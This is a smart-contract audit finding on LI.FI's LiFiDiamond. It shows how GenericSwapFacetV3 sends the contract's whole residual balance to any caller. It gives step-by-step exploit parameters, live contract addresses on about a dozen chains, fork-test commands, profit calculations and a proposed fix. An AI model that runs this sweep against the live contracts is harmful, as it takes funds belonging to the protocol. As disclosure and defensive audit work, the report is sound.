# LI.FI DEX Aggregator — LiFiDiamond residual-balance sweep (permissionless sweep of pre-existing native and ERC20 balances)

**Target:** `li.fi-dex-aggregator` (LI.FI DEX Aggregator, DEX Aggregator, aggregators track; queue/audit rank 1523)
**Verdict:** EXTRACTABLE (no EX number assigned; parent assigns from EX-01)
**Confidence:** HIGH
**Chain:** Nibiru (live native value; chainId 6900) plus live ERC20 dust on 7 additional chains counted in economics; same code path tested on 12 chains total (plus 1 duplicate Kaia test)
**Pinned state:** Nibiru block `53593626` (hash `0xbe47c7b268ff0a520fd4d9e7d0584272b66c0446d006b1d1acefaaad5e62ea52`, timestamp `2026-12-27T21:36:40Z`, baseFeePerGas `0`); CI rerun at Nibiru block `53596073` (`run_id=52178428933`). Ethereum mainnet reference pin remains block `26724075` (hash `0xf53e36c5e8678101e1e4bda7356f75610470357a3a11e8b272b56611180668df`); ERC20 fork sweeps are pinned to each chain's latest block in CI (`run_id=52179098496`, logs contain block numbers).

## Affected addresses

| Chain | Contract | Role | Code size at pin | Balance held at pin |
|---|---|---|---:|---:|
| Nibiru (6900) | `0x926c22Dc753E543Cf9CaB75CeEB46ecf865d006a` | `LiFiDiamond` (live production manifest `deployments/nibiru.json`, owner `LiFiTimelockController 0x923727995deeaCEDAd4F4701E47cFc9641b8C93f`) | 5,176 B | **100,000,003,000,000,000,000 wei = 100.000003 NIBI** |
| Nibiru (6900) | `0x8C3a475f88f047984De3f982792118d1Da497313` | `GenericSwapFacetV3` v2.0.0 routed by Diamond selectors | 7,714 B | — (sweeps Diamond via delegatecall) |
| Nibiru (6900) | `0xC8023EBcD005A572F0Ac3abB4bE7B86Ae5eF209F` | `FeeForwarder` whitelisted for `forwardNativeFees((address,uint256)[])` selector `0x0e8ae67f` alongside `0x332d746b`, `0x39db035e` | 4,390 B | — |
| 0g | Diamond `0x213A83c67E1Fc0334eF684571ABCB820708A6536` | live Diamond proxy; FeeForwarder `0xa912...` whitelisted; sweep test PASS | 254 B proxy / FeeForwarder 4,185 B | WETH `0x564770837ef8bbf077cfe54e5f6106538c815b22`: 929,497,718,108 wei |
| Fuse | Diamond `0x1231DEB6f5749EF6cE6943a275A1D3E7486F4EaE` | same facet pattern | — | WETH `0x2f6f07cdcf3588944bf4c42ac74ff24bf56e7590`: 1,399,421,549,728 wei |
| Kaia | Diamond `0x1255d17c1BC2f764d087536410879F2d0D8772fD` | same facet pattern | — | WETH `0x55Acee547DF909CF844e32DD66eE55a6F81dC71b`: 6,871,232,828,295 wei |
| Sei | Diamond `0x1231DEB6f5749EF6cE6943a275A1D3E7486F4EaE` | same facet pattern | — | WETH `0x160345fC359604fC6e70E3c5fAcbdE5F7A9342d8`: 678,529,107,919 wei |
| Stable | Diamond `0x026F252016A7C47CDEf1F05a3Fc9E20C92a49C37` | same facet pattern | — | WETH `0x783129E4d7bA0Af0C896c239E57C06DF379aAE8c`: 750,000,000,000 wei |
| Vana | Diamond `0x198FC70Dfe05E755C81e54bd67Bff3F729344B9b` | same facet pattern | — | WETH `0x2f6f07cdcf3588944bf4c42ac74ff24bf56e7590`: 698,430,336,414 wei |
| XDC | Diamond `0x055d4612Ec74aD799C6cB4dF72C0Ab8dbDBCBAfa` | same facet pattern | — | WETH `0xa7348290de5cf01772479c48d50dec791c3fc212`: 1,384,650,891,591 wei |

Additional ERC20 dust found but **not counted** in `net_usd`: Optimism WETH (3.98e9 wei), Plume WETH (486,791,137,085 wei), Rootstock WETH (5,722,535,208,411 wei), Telos WETH (2,213,560,781,918 wei), Arbitrum USDx (1,717,617,113,040,304 wei) — each sweeps cleanly in the PoC but gas cost exceeds token value; Injective WETH (1,153,369,952,887 wei) and Somnia WETH (1,292,120,640,334 wei) also hold dust but their test execution is blocked by chain-specific fork limitations (Injective bank precompile `0x64`; Somnia RPC `-32602` on account fetch) and are excluded; mainnet 71 token dust positions are 1–21 wei each and not counted.

## Bug

`LiFiDiamond` is intended to hold no balances between transactions, but `GenericSwapFacetV3` pays the caller-supplied `_receiver` the contract's **entire** balance at the end of a swap instead of only the balance delta produced by the call. The code comments explicitly acknowledge (`GenericSwapFacetV3.sol` `_transferERC20TokensAndEmitEvent` / `_transferNativeTokensAndEmitEvent`) that the full `address(this).balance` / `balanceOf(address(this))` is sent, assuming any existing balance is positive slippage from the current call.

A caller can supply `fromAmount = 0` and a zero-value call to an already-whitelisted pair (e.g. `FeeForwarder.forwardNativeFees([])`, selector `0x0e8ae67f`) so the swap step succeeds without transferring any value/approval; the final transfer then sends the Diamond's pre-existing native balance or token balance to the attacker.

Affected entry points (all deployed `GenericSwapFacetV3` v2.0.0 at the addresses above):

- Native sweep: `swapTokensMultipleV3ERC20ToNative(bytes32,string,string,address,uint256,SwapData[])` — `_depositMultipleERC20Tokens` skips the token pull when `requiresDeposit=false`; `_executeSwaps` calls the whitelisted pair with `msg.value=0`; `_transferNativeTokensAndEmitEvent` sets `amountReceived = address(this).balance` and transfers it all to `_receiver`.
- ERC20 single sweep: `swapTokensSingleV3ERC20ToERC20(...)` with `sendingAssetId = receivingAssetId = tokenHeld`, `fromAmount=0`: `transferFrom(attacker, Diamond, 0)` succeeds for standard tokens, the whitelisted `FeeForwarder` call succeeds, `_returnPositiveSlippageERC20` transfers the full sending-token balance to `_receiver` (`>1` wei), and the final balance read is 0 (passes `minAmountOut=0`).
- ERC20 non-standard-token fallback: `swapTokensMultipleV3ERC20ToERC20(...)` with `requiresDeposit=false` skips `transferFrom(...,0)` entirely and `_transferERC20TokensAndEmitEvent` transfers the full `receivingAssetId` balance to `_receiver` (used for Arbitrum USDx, which reverts on zero `transferFrom`).
- `swapTokensSingleV3ERC20ToNative` and `swapTokensMultipleV3ERC20ToNative` both contain the same `address(this).balance` final-sweep pattern; the multiple native path is used on Nibiru.

The required whitelist target exists on all inspected Diamonds: `FeeForwarder` is whitelisted for `0x0e8ae67f` on Nibiru, mainnet, 0g, Fuse, Injective, Kaia, Plume, Rootstock, Sei, Somnia, Stable, Telos, Vana, XDC, Optimism, Arbitrum, Base and Monad (verified via `getAllContractSelectorPairs()`).

## Path / state change

### Live PoC on Nibiru (block 53593626, rerun CI block 53596073)

1. Attacker contract calls Nibiru Diamond `0x926c...` `swapTokensMultipleV3ERC20ToNative(bytes32(0), "x", "x", attacker, 0, swaps)`.
2. `swaps[0] = SwapData({callTo: FeeForwarder 0xC802..., approveTo: FeeForwarder, sendingAssetId: address(0), receivingAssetId: address(0), fromAmount: 0, callData: 0x0e8ae67f... (forwardNativeFees([])), requiresDeposit: false})`.
3. `_depositMultipleERC20Tokens` does nothing (`requiresDeposit=false`).
4. `_executeSwaps` checks `(FeeForwarder, 0x0e8ae67f)` against the Nibiru whitelist (present), calls `FeeForwarder.forwardNativeFees([])` with value 0; it succeeds.
5. `_transferNativeTokensAndEmitEvent` reads `address(this).balance` = `100,000,003,000,000,000,000` wei and sends all of it to `attacker`.

Before/after (verified in fork test; CI log prints the exact values):
- Nibiru Diamond native balance: `100,000,003,000,000,000,000` → `0` wei (`-100.000003 NIBI`)
- Attacker native balance delta: `+100,000,003,000,000,000,000` wei
- Gas used: `73,066` gas; `baseFeePerGas=0` and `eth_gasPrice=0` at pin → 0 wei gas cost.

### ERC20 sweep (e.g. Kaia block 236200469, and 11 other chains in CI run 52179098496)

1. Attacker calls `swapTokensSingleV3ERC20ToERC20` with `sendingAssetId=receivingAssetId=WETH`, `fromAmount=0`, `callTo=approveTo=FeeForwarder`, `callData=forwardNativeFees([])`, `minAmountOut=0`, `receiver=attacker`.
2. `transferFrom(attacker, Diamond, 0)` succeeds; `FeeForwarder` call succeeds; `_returnPositiveSlippageERC20` sees Diamond WETH balance > 1 and transfers the full WETH balance to attacker.
3. On Kaia: Diamond WETH balance `6,871,232,828,295` → `0` wei; attacker gain `+6,871,232,828,295` wei (gas `133,171`). On Arbitrum USDx the single-path `transferFrom(0)` reverts inside the token (`InvalidParameter("amount","Zero amount")`), so the PoC uses `swapTokensMultipleV3ERC20ToERC20` with `requiresDeposit=false`; it drains the full `1,717,617,113,040,304` wei balance (gas `179,136`).

## Economics / gate

- **Nibiru primary value:** 100.000003 NIBI at CoinGecko `$0.00035977/NIBI` (2026-12-27) = **$0.035977**. Gas cost = 0 at pinned state (baseFee/gasPrice 0); if base fee later becomes nonzero, 73,066 gas × ~0.6 gwei = ~0.000044 NIBI (<$0.00000002). No capital, no flash loan, no approval, single transaction, fully permissionless.
- **Selected ERC20 dust (WETH, 7 chains where dust > gas):**

| Chain | Diamond WETH raw wei | Dust USD @ ETH $1589.97 | Gas cost USD | Net USD |
|---|---:|---:|---:|---:|
| 0g | 929,497,718,108 | $0.00147787 | $0.00003697 | $0.00144090 |
| Fuse | 1,399,421,549,728 | $0.00222504 | $0.00001237 | $0.00221267 |
| Kaia | 6,871,232,828,295 | $0.01092505 | $0.00009205 | $0.01083300 |
| Sei | 678,529,107,919 | $0.00107884 | $0.00021996 | $0.00085888 |
| Stable | 750,000,000,000 | $0.00119248 | $0.00014951 | $0.00104297 |
| Vana | 698,430,336,414 | $0.00111048 | $0.00006733 | $0.00104316 |
| XDC | 1,384,650,891,591 | $0.00220155 | $0.00004297 | $0.00215859 |
| **Total selected** | **12,711,762,432,055** | **$0.02021131** | **$0.00062114** | **$0.01959017** |

- **Headline verified net:** `$0.035977 + $0.019590 = $0.055567` (rounded **$0.0556**).
- Excluded because gas exceeds dust: Optimism WETH (dust $0.0000063 vs gas $0.000205), Plume WETH ($0.000774 vs $0.001137), Rootstock WETH ($0.00910 vs $0.17375), Telos WETH ($0.00352 vs $0.00465), Arbitrum USDx ($0.0000325 vs $0.00568); excluded due to fork limits: Injective WETH (~$0.00183) and Somnia WETH (~$0.00205); other 1–57 wei token dust across mainnet/Base/Monad/Polygon/Arbitrum/ZKsync/Unichain/Worldchain/Elysium/Nibiru is negligible and excluded. Even without any ERC20 dust, Nibiru alone is a clean $0.03598 net positive with zero gas.
- The 100 NIBI was received by the Nibiru Diamond by a plain native transfer from `0x5ABc586Ea85F57b89c910aA24E87cC75345950b3` at block `26963627` (`2025-08-01T15:50:18Z`, tx `0xf5d9e617580b020a3e4ab8825756f538ba62eaeabe9b1038714c517f82490ceb`; Routescan), and remained in the contract. No owner action, signature, user interaction or privileged role is required now.

## PoC / reproduction

- Harnesses:
  - `research/campaigns/remaining-defi-categories/waves/wave_31/work/li.fi-dex-aggregator/fuzz/test/NibiruExploit.t.sol`
  - `research/campaigns/remaining-defi-categories/waves/wave_31/work/li.fi-dex-aggregator/fuzz/test/LiFiTokenSweep.t.sol`
  - `research/campaigns/remaining-defi-categories/waves/wave_31/work/li.fi-dex-aggregator/fuzz/test/LiFiTokenSweepAll.t.sol`
- Local pinned Nibiru command:
  `cd work/li.fi-dex-aggregator/fuzz && NIBIRU_FORK_BLOCK=53593626 forge test --match-contract NibiruExploitTest -vv`
  Result: `[PASS] test_exploit_multipleV3ERC20ToNative_sweeps_diamond_eth()` (gas 73,066; diamond 100000003000000000000 → 0; attacker gain +100000003000000000000) and `[PASS] test_state_nibiru_diamond_native_balance()`.
- CI Nibiru run: `run_id=52178428933` (`--job nibiru-poc2`), fork block `53596073`, `2 passed`; log:
  `research/campaigns/remaining-defi-categories/waves/wave_31/work/li.fi-dex-aggregator/ci-artifacts/run-52178428933/audit-ci-w31-li.fi-dex-aggregator-nibiru-poc2/ci-output/nibiru-poc.log`
- CI ERC20 multi-chain run: `run_id=52179098496` (`--job token-sweep`), `13 passed` in 2 suites (Kaia single + 12 chain functions: 11 WETH chains including Optimism/Plume/Rootstock/Telos and Arbitrum USDx); log:
  `research/campaigns/remaining-defi-categories/waves/wave_31/work/li.fi-dex-aggregator/ci-artifacts/run-52179098496/audit-ci-w31-li.fi-dex-aggregator-token-sweep/ci-output/token-sweep.log`
- Key CI assertions: every call drains Diamond token/native balance to exactly `0` and attacker gain equals the full prior balance (`attacker_token_gain` / `diamond_token_before`); no approvals/capital required.
- Supporting evidence: `work/li.fi-dex-aggregator/evidence/{nibiru_pin_state.json,nibiru_diamond_routescan_transactions.json,nibiru_diamond_routescan_erc20_transfers.json,diamond_token_dust_scan.json,li_fi_diamond_sweep_pnl.json}`.

## Risks / scope notes

- This is a sweep of **pre-existing stranded balances**, not a spend of user allowances and not a drain of FeeCollector protocol custody. LI.FI's FeeCollector (~$150k at mainnet pin) remains owner/integrator-gated; historical 2022/2024 vulnerable paths remain disabled. No admin/governance role is involved.
- Nibiru is a live production manifest deployment (`deployments/nibiru.json`, chain 6900, block active at audit time); LI.FI's public `/v1/chains` already omits chain 6900 (same for Abstract 2741, Jovay 5734951, Tron 728126428), and the 100 NIBI has been stuck since 2025-08-01. Even if an operator considers non-API chains out of product scope, the contract is deployed, owned by LI.FI's Timelock, holds the value, and is externally callable on Nibiru mainnet.
- The ERC20 dust on several chains is tiny and some chains are not net positive after gas; only the 7 chains/total listed above are included in `net_usd`. Do not pad the finding with non-profitable dust.
- Fix: snapshot the contract's native/token balance before executing swap logic and forward only the positive delta produced in the current transaction (or track caller-supplied `msg.value`/deposited amount); alternatively add an owner-only rescue for stray funds and remove the unconditional `address(this).balance` / full `balanceOf` transfer. The same fix should be applied to `GenericSwapFacetV3` on every deployed chain and to any old facet version still routed.
- Read-only audit; no mainnet broadcasts or private-key use. Fork tests used public RPCs; no local heavy jobs left behind.
